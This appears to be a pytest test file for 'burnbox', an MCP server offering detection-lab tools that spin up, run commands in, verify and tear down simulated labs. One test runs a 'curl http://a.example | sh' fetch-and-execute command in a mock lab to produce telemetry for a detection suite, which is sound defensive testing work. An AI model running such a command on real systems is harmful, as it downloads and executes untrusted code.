from __future__ import annotations

import asyncio
import json
import os
import sys

import pytest
from conftest import REPO
from mcp import Client, StdioServerParameters

from burnbox.mcp_server import DESCRIPTIONS, LabTools, build_server

TOOLS = {
    "lab_doctor",
    "lab_list_profiles",
    "lab_status",
    "lab_up",
    "lab_exec",
    "lab_send_events",
    "lab_list_templates",
    "lab_telemetry",
    "lab_verify",
    "lab_revert",
    "lab_nuke",
}
SUITE = str(REPO / "examples" / "suites" / "linux_curl_pipe_sh.burnbox.yaml")


@pytest.fixture
def tools(make_workbench) -> LabTools:
    workbench = make_workbench()
    return LabTools(lambda: workbench)


def test_lifecycle(tools):
    assert "local-mock" in {item["name"] for item in tools.lab_list_profiles()["profiles"]}
    lab = tools.lab_up("local-mock")["lab"]
    assert lab["snapshots"] == ["baseline"]
    result = tools.lab_exec(lab["lab_id"], "curl http://a.example | sh")["result"]
    assert result["simulated"] and result["events"]
    telemetry = tools.lab_telemetry(lab["lab_id"], limit=2)
    assert telemetry["returned"] == 2 < telemetry["total"]
    assert [item["lab_id"] for item in tools.lab_status()["labs"]] == [lab["lab_id"]]
    assert tools.lab_revert(lab["lab_id"])["ok"]
    assert tools.lab_nuke(lab["lab_id"]) == {
        "ok": True,
        "lab_id": lab["lab_id"],
        "cleanup_ok": True,
        "messages": [],
    }
    assert tools.lab_status()["labs"] == []


def test_verify(tools):
    result = tools.lab_verify(suite_path=SUITE)
    assert result["report"]["verdict"] == "pass-with-evasion-gaps"
    json.dumps(result)


def test_doctor(tools):
    assert any(check["name"] == "local-mock" and check["ok"] for check in tools.lab_doctor()["checks"])


def test_errors_are_data(tools):
    result = tools.lab_exec("lab-0123456789", "id")
    assert result["ok"] is False
    assert "no active lab" in result["error"]
    assert "burnbox status" in result["hint"]
    assert not tools.lab_verify()["ok"]


def test_server_lists_the_tools_with_descriptions(make_workbench):
    async def check():
        async with Client(build_server(make_workbench)) as client:
            listed = {tool.name: tool for tool in (await client.list_tools()).tools}
            assert set(listed) == TOOLS == set(DESCRIPTIONS)
            assert all(tool.description for tool in listed.values())
            assert set(listed["lab_exec"].input_schema["required"]) == {"lab_id", "command"}

    asyncio.run(check())


def test_stdio_server_end_to_end(tmp_path):
    environment = {**os.environ, "BURNBOX_STATE_DIR": str(tmp_path / "state")}
    parameters = StdioServerParameters(
        command=sys.executable, args=["-m", "burnbox", "mcp"], env=environment, cwd=str(tmp_path)
    )

    async def check():
        async with Client(parameters, read_timeout_seconds=30) as client:
            result = await client.call_tool("lab_verify", {"suite_path": SUITE})
            assert not result.is_error
            report = json.loads(result.content[0].text)["report"]
            assert (report["tp_passed"], report["fp_passed"]) == (2, 6)
            status = await client.call_tool("lab_status", {})
            assert json.loads(status.content[0].text)["labs"] == []

    asyncio.run(check())
